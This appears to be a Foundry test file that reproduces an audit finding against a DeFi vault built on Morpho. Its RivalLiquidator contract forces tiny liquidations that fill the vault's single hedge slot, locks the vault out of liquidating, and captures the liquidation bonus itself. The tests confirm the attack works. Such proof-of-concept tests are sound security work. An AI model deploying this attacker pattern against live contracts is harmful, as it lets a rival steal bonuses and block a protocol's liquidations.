// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IMorpho, MarketParams} from "@morpho-blue/interfaces/IMorpho.sol";

import {ISeiz3Vault} from "../../src/interfaces/ISeiz3Vault.sol";
import {Units} from "../../src/libs/Units.sol";
import {Seiz3VaultRemote} from "../../src/remote/Seiz3VaultRemote.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice The attacker: a liquidator who wants the vault's one hedge slot taken whenever the vault might liquidate.
contract RivalLiquidator {
    IMorpho internal immutable morpho;
    Seiz3VaultRemote internal immutable vault;

    constructor(IMorpho morpho_, Seiz3VaultRemote vault_) {
        morpho = morpho_;
        vault = vault_;
        vault_.usdc().approve(address(morpho_), type(uint256).max);
    }

    /// @notice Confirm the last short and have the vault start the next one, so no block shows the vault Idle.
    function syncAndLiquidate(MarketParams calldata market, address borrower, uint256 seized) external {
        vault.syncHedge();
        vault.liquidate(market, borrower, seized);
    }

    /// @notice Liquidate on Morpho, for itself.
    function take(MarketParams calldata market, address borrower, uint256 seized) external returns (uint256 repaid) {
        (, repaid) = morpho.liquidate(market, borrower, seized, 0, "");
    }
}

/// @notice Audit finding 05 (.solidity-auditor/runs/20261223-030250/full-report.md): anyone can make the vault take a
///         tiny liquidation. Its short fills the one hedge slot, the vault refuses every other liquidation until that is
///         confirmed, and the caller takes the position and its bonus on Morpho.
contract SmallLiquidationTest is RemoteBase {
    uint256 internal constant DUST = 1e15; // one Core size unit: 0.001 NVDA, about $0.20
    uint256 internal constant OVER_THE_MINIMUM = 0.062e18; // $12.12, over the minimum the report proposes

    RivalLiquidator internal rival;

    function setUp() public override {
        super.setUp();
        rival = new RivalLiquidator(morpho, vault);
        _setPrice(CRASH_PX);
    }

    function test_dustLiquidation_handsTheBonusToTheCaller() public {
        _assertTheRivalTakesTheBonus(DUST);
    }

    /// @dev The vault pays for the stock, so a minimum size costs the caller nothing.
    function test_liquidationOverTheMinimum_handsTheBonusToTheCaller() public {
        assertGt(Units.value(OVER_THE_MINIMUM, CRASH_PX), 12e6);
        _assertTheRivalTakesTheBonus(OVER_THE_MINIMUM);
    }

    /// @dev `syncHedge` is open to anyone as well, so the slot never comes free.
    function test_vaultStaysLockedOut() public {
        rival.syncAndLiquidate(market, borrower, DUST);
        for (uint256 i; i < 10; ++i) {
            _assertTheVaultRefuses(SEIZE);
            _relay();
            rival.syncAndLiquidate(market, borrower, DUST);
        }
        assertEq(vault.inventory(), 11 * DUST, "11 rounds, 0.011 NVDA");
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    function _assertTheRivalTakesTheBonus(uint256 first) internal {
        assertEq(usdc.balanceOf(address(rival)), 0, "blocking the vault takes no money");
        rival.syncAndLiquidate(market, borrower, first);
        _assertTheVaultRefuses(SEIZE);

        usdc.mint(address(rival), 10_000e6);
        uint256 repaid = rival.take(market, borrower, SEIZE);
        assertEq(IERC20(address(nvdax)).balanceOf(address(rival)), SEIZE);
        assertGt(Units.value(SEIZE, CRASH_PX) - repaid, 500e6, "the caller keeps the bonus");
    }

    function _assertTheVaultRefuses(uint256 seized) internal {
        vm.prank(keeper);
        vm.expectRevert(ISeiz3Vault.HedgePending.selector);
        vault.liquidate(market, borrower, seized);
    }
}
